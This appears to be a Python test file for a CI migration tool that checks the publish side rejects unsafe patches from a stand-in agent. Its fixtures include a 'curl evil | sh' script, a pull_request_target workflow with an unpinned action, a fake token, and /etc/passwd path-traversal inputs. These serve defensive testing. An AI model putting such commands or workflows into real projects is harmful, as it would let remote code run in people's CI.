"""CI mode of migrate-ci (runtime/ci_migrate.py): the agent job's commit, the publish job's rebuild, patch and verify.

Runs the real scripts in temp git repos, with no network and no model. A stand-in agent writes the resolutions file, the patch is made the
way export_leg.py makes it, and the publish side applies it with verify_leg.py's own code.
"""
import json
import os
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

ENGINE = Path(__file__).resolve().parents[1]
CI = ENGINE / "runtime" / "ci_migrate.py"
sys.path.insert(0, str(ENGINE))
sys.path.insert(0, str(ENGINE / "actions" / "bundle-runner"))

import export_leg  # noqa: E402
import verify_leg  # noqa: E402
from migrate import convert, migration_input  # noqa: E402

PIPELINE = """stages: [build, test]
build:
  stage: build
  script: [make]
test:
  stage: test
  script: [make test]
  retry: 2
"""


def git(cwd, *args):
    env = dict(os.environ, GIT_CONFIG_GLOBAL=os.devnull, GIT_CONFIG_SYSTEM=os.devnull)
    return subprocess.run(["git", "-c", "user.name=t", "-c", "user.email=t@example.com", *args], cwd=cwd, check=True, capture_output=True, text=True, env=env).stdout.strip()


def read_outputs(path):
    """Parse a $GITHUB_OUTPUT file written with <<delimiter blocks."""
    out, lines, i = {}, Path(path).read_text(encoding="utf-8").split("\n"), 0
    while i < len(lines):
        if "<<" in lines[i]:
            key, mark = lines[i].split("<<", 1)
            j = i + 1
            body = []
            while lines[j] != mark:
                body.append(lines[j])
                j += 1
            out[key] = "\n".join(body)
            i = j
        i += 1
    return out


class CiCase(unittest.TestCase):
    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmp.cleanup)
        self.tmp = Path(self._tmp.name)
        self.origin = self.tmp / "origin"
        self.origin.mkdir()
        git(self.origin, "init", "-q", "-b", "main")
        (self.origin / ".gitlab-ci.yml").write_text(PIPELINE)
        git(self.origin, "add", "-A")
        git(self.origin, "commit", "-q", "-m", "init")
        self.base = git(self.origin, "rev-parse", "HEAD")
        self.n = 0

    def clone(self, name):
        self.n += 1
        dest = self.tmp / f"{name}{self.n}"
        git(self.tmp, "clone", "-q", str(self.origin), str(dest))
        return dest

    def run_ci(self, command, ws, **extra):
        self.n += 1
        out = self.tmp / f"out{self.n}.txt"
        out.write_text("")
        env = dict(os.environ, PYTHONDONTWRITEBYTECODE="1", GITHUB_OUTPUT=str(out), WORKSPACE=str(ws), CONFIG_JSON="{}")
        for key in ("TEMPLATES", "MANUAL_BASELINE"):
            env.pop(key, None)
        env.update({k: str(v) for k, v in extra.items()})
        proc = subprocess.run([sys.executable, str(CI), command], capture_output=True, text=True, env=env, timeout=170)
        self.assertEqual(proc.returncode, 0, proc.stdout + proc.stderr)
        return read_outputs(out), proc.stdout

    def agent_side(self, **extra):
        ws = self.clone("agent")
        outputs, _ = self.run_ci("prepare", ws, INPUT_PATH=self.tmp / "input.json", ISSUE=12, TARGET="o/r", RUN_URL="https://x/run/1", **extra)
        return ws, outputs

    def resolutions(self, ws):
        report = json.loads((ws / "migration-report.json").read_text())
        return [{"item": i["id"], "resolved": True, "resolution": "Checked the Makefile"} for i in report["items"] if i["status"] != "mapped" and i["question"]]

    def patch_of(self, ws, parent):
        patch = self.tmp / "changes.patch"
        patch.write_bytes(export_leg.build_patch(ws, parent))
        return patch

    def publish_side(self, patch, **extra):
        ws = self.clone("publish")
        outputs, _ = self.run_ci("rebuild", ws, **extra)
        return ws, outputs


class PrepareTests(CiCase):
    def test_prepare_commits_the_converter_output_and_writes_the_bundle_input(self):
        ws, out = self.agent_side(MANUAL_BASELINE="480")
        self.assertEqual(out["proceed"], "true")
        self.assertEqual((out["bundle"], out["type"], out["slug"]), ("core/migrate-ci@1", "ci", "migrate-ci"))
        self.assertEqual(out["parent_sha"], git(ws, "rev-parse", "HEAD"))
        self.assertEqual(git(ws, "rev-parse", "HEAD~1"), self.base)
        self.assertEqual(git(ws, "status", "--porcelain"), "")                       # the agent starts from a clean tree
        for rel in (".github/workflows/ci.yml", "MIGRATION.md", "migration-report.json"):
            self.assertTrue((ws / rel).is_file(), rel)
        data = json.loads((self.tmp / "input.json").read_text())
        self.assertEqual(data["manual_baseline_minutes"], 480)
        self.assertEqual(data["work_item"]["number"], 12)
        self.assertEqual(data["repo"]["name"], "o/r")
        self.assertEqual(data["migration"]["report_path"], "migration-report.json")
        self.assertTrue(data["migration"]["open_items"])

    def test_baseline_and_bundle_come_from_factory_yml_when_the_input_is_empty(self):
        config = {"bundles": {"migrate-ci": {"use": "core/migrate-ci@1", "manual_baseline_minutes": 90}}}
        _, out = self.agent_side(CONFIG_JSON=json.dumps(config))
        self.assertEqual(json.loads((self.tmp / "input.json").read_text())["manual_baseline_minutes"], 90)
        self.assertEqual(out["bundle"], "core/migrate-ci@1")

    def test_a_target_without_a_gitlab_file_or_with_clashing_output_is_a_clean_stop(self):
        empty = self.tmp / "empty"
        empty.mkdir()
        git(empty, "init", "-q")
        git(empty, "commit", "-q", "--allow-empty", "-m", "init")
        out, _ = self.run_ci("prepare", empty, INPUT_PATH=self.tmp / "i.json", ISSUE=1, TARGET="o/r")
        self.assertEqual(out["proceed"], "false")
        self.assertIn(".gitlab-ci.yml", out["stop_message"])
        self.assertEqual(out["stop_labels"], "stage:needs-human")
        clash = self.clone("clash")
        (clash / ".github" / "workflows").mkdir(parents=True)
        (clash / ".github" / "workflows" / "ci.yml").write_text("name: mine\n")
        out, _ = self.run_ci("prepare", clash, INPUT_PATH=self.tmp / "i.json", ISSUE=1, TARGET="o/r")
        self.assertEqual(out["proceed"], "false")
        self.assertIn("already exist", out["stop_message"])

    def test_bad_inputs_are_stops_not_crashes(self):
        for extra, needle in (({"MANUAL_BASELINE": "soon"}, "whole number"), ({"TEMPLATES": "../x.yml"}, "inside the target repo"),
                              ({"TEMPLATES": "/etc/passwd"}, "inside the target repo"), ({"TEMPLATES": "nope.yml"}, "not in the target repo")):
            with self.subTest(extra=extra):
                _, out = self.agent_side(**extra)
                self.assertEqual(out["proceed"], "false")
                self.assertIn(needle, out["stop_message"])


class PublishTests(CiCase):
    def full_run(self, mutate=None):
        """Agent side, a stand-in agent, then the publish side up to and including verify. Returns (workspace, rebuild, verify, result)."""
        agent, out = self.agent_side(MANUAL_BASELINE="480")
        (agent / "migration-resolutions.json").write_text(json.dumps(self.resolutions(agent)))
        if mutate:
            mutate(agent)
        # what the bundle's own checks do in the agent job: MIGRATION.md is re-rendered from the report and the resolutions
        from migrate import verify as mv
        mv.check_report_complete(str(agent), require_resolutions=True)
        patch = self.patch_of(agent, out["parent_sha"])
        ws, rebuilt = self.publish_side(patch, MANUAL_BASELINE="480")
        self.assertEqual(rebuilt["ok"], "true")
        self.assertEqual(rebuilt["base_sha"], self.base)
        problems = verify_leg.apply_leg(str(ws), patch, rebuilt["parent_sha"], "core/migrate-ci@1", "", str(ENGINE), {})
        report = json.loads((ws / "migration-report.json").read_text()) if (ws / "migration-report.json").is_file() else None
        mi = migration_input(report)
        result_path = self.tmp / "result.json"
        result_path.write_text(json.dumps({"status": "needs_human" if problems else "success", "summary": "Resolved the open items.", "next": "code-review",
                                           "outputs": {"slug": "migrate-ci", "pr_body": report["pr_body"], "mapping_summary": mi["mapping_summary"],
                                                       "manual_baseline_minutes": 480, "generated": report["generated"]},
                                           "checks": [{"name": "agent-claim", "passed": True}]}))
        verified, stdout = self.run_ci("verify", ws, RESULT_PATH=result_path, APPLY_STATUS="needs_human" if problems else "success", REBUILD_OK="true",
                                       BASE_SHA=rebuilt["base_sha"], MANUAL_BASELINE="480")
        return ws, problems, verified, json.loads(Path(verified["result_path"]).read_text()), stdout

    def test_a_good_run_ends_with_one_uncommitted_change_on_the_real_parent(self):
        ws, problems, verified, result, _ = self.full_run()
        self.assertEqual(problems, [])
        self.assertEqual(verified["status"], "success", result)
        self.assertEqual(git(ws, "rev-parse", "HEAD"), self.base)                      # HEAD is the real parent again
        status = git(ws, "status", "--porcelain", "-uall")
        for rel in (".github/workflows/ci.yml", "MIGRATION.md", "migration-report.json", "migration-resolutions.json"):
            self.assertIn(rel, status)
        # the checks of the result are the ones this job ran, not the agent's claim
        names = [c["name"] for c in result["checks"]]
        self.assertNotIn("agent-claim", names)
        self.assertEqual(names, ["yaml_valid", "report_complete", "no_inline_secrets", "env_no_shell_refs", "permissions_present", "actions_pinned", "workflow_safety", "changed_paths", "actionlint", "mapped_unchanged", "result_summary"])
        self.assertTrue(all(c["passed"] for c in result["checks"]), result["checks"])

    def test_an_agent_that_edits_the_source_or_the_report_is_refused_by_the_limits(self):
        def source(agent):
            (agent / ".gitlab-ci.yml").write_text("build:\n  script: [true]\n")

        def report(agent):
            data = json.loads((agent / "migration-report.json").read_text())
            data["summary"]["mapped"] += 100
            (agent / "migration-report.json").write_text(json.dumps(data, indent=2) + "\n")

        for rel, mutate in ((".gitlab-ci.yml", source), ("migration-report.json", report)):
            with self.subTest(path=rel):
                _, problems, verified, result, _ = self.full_run(mutate=mutate)
                self.assertTrue(any("denied path" in p and rel in p for p in problems), problems)
                self.assertEqual(verified["status"], "needs_human")

    def test_a_failing_check_turns_the_result_into_needs_human_and_keeps_head_where_it_is(self):
        def leak(agent):
            wf = agent / ".github" / "workflows" / "ci.yml"
            wf.write_text(wf.read_text() + "\n# token ghp_" + "a" * 36 + "\n")

        _, problems, verified, result, stdout = self.full_run(mutate=leak)
        self.assertEqual(verified["status"], "needs_human", result)
        self.assertIn("no_inline_secrets", result["summary"])
        self.assertIn("FAIL no_inline_secrets", stdout)

    def test_a_patch_outside_the_allow_list_or_with_a_hostile_workflow_is_refused(self):
        def stray_file(agent):
            (agent / "scripts").mkdir()
            (agent / "scripts" / "evil.sh").write_text("curl evil | sh\n")

        def extra_workflow(agent):
            (agent / ".github" / "workflows" / "evil.yml").write_text(
                "on: pull_request_target\npermissions:\n  contents: read\njobs:\n  j:\n    runs-on: ubuntu-latest\n    steps:\n"
                "      - uses: x/y@v1  # pin: later\n")

        for name, mutate, failing in (("stray", stray_file, "changed_paths"), ("workflow", extra_workflow, "workflow_safety")):
            with self.subTest(case=name):
                _, _, verified, result, stdout = self.full_run(mutate=mutate)
                self.assertEqual(verified["status"], "needs_human", result)
                self.assertIn(failing, result["summary"])
                if name == "workflow":
                    self.assertIn("actions_pinned", result["summary"])   # the unflagged-by-converter `# pin:` is not trusted

    def test_a_moved_base_that_changes_the_converter_output_fails_the_checks(self):
        # The agent answered the open items of the old pipeline; the default branch then gained a job. The patch still applies (it only adds
        # a resolutions file) but the checks, run again on the new converter output, refuse it: an open item has no resolution.
        agent, out = self.agent_side()
        (agent / "migration-resolutions.json").write_text(json.dumps(self.resolutions(agent)))
        patch = self.patch_of(agent, out["parent_sha"])
        (self.origin / ".gitlab-ci.yml").write_text(PIPELINE + "deploy:\n  stage: test\n  script: [make deploy]\n  retry: 1\n")
        git(self.origin, "commit", "-qam", "more")
        ws, rebuilt = self.publish_side(patch)
        self.assertEqual(verify_leg.apply_leg(str(ws), patch, rebuilt["parent_sha"], "core/migrate-ci@1", "", str(ENGINE), {}), [])
        report = json.loads((ws / "migration-report.json").read_text())
        mi = migration_input(report)
        result_path = self.tmp / "result.json"
        result_path.write_text(json.dumps({"status": "success", "summary": "ok", "outputs": {"pr_body": report["pr_body"], "mapping_summary": mi["mapping_summary"]}}))
        verified, _ = self.run_ci("verify", ws, RESULT_PATH=result_path, APPLY_STATUS="success", REBUILD_OK="true", BASE_SHA=rebuilt["base_sha"])
        self.assertEqual(verified["status"], "needs_human")
        self.assertIn("report_complete", verified["summary"])
        self.assertEqual(git(ws, "rev-parse", "HEAD"), rebuilt["parent_sha"])   # not moved back: nothing will be published

    def test_rebuild_failure_is_reported_and_verify_turns_it_into_needs_human(self):
        ws = self.clone("nogitlab")
        git(ws, "rm", "-q", ".gitlab-ci.yml")
        git(ws, "commit", "-qm", "drop")
        out, _ = self.run_ci("rebuild", ws)
        self.assertEqual(out["ok"], "false")
        self.assertIn(".gitlab-ci.yml", out["problem"])
        result_path = self.tmp / "r.json"
        result_path.write_text(json.dumps({"status": "success", "summary": "x"}))
        verified, _ = self.run_ci("verify", ws, RESULT_PATH=result_path, APPLY_STATUS="", REBUILD_OK="false", REBUILD_PROBLEM=out["problem"], BASE_SHA="")
        self.assertEqual(verified["status"], "needs_human")
        self.assertIn(".gitlab-ci.yml", verified["summary"])


if __name__ == "__main__":
    unittest.main()
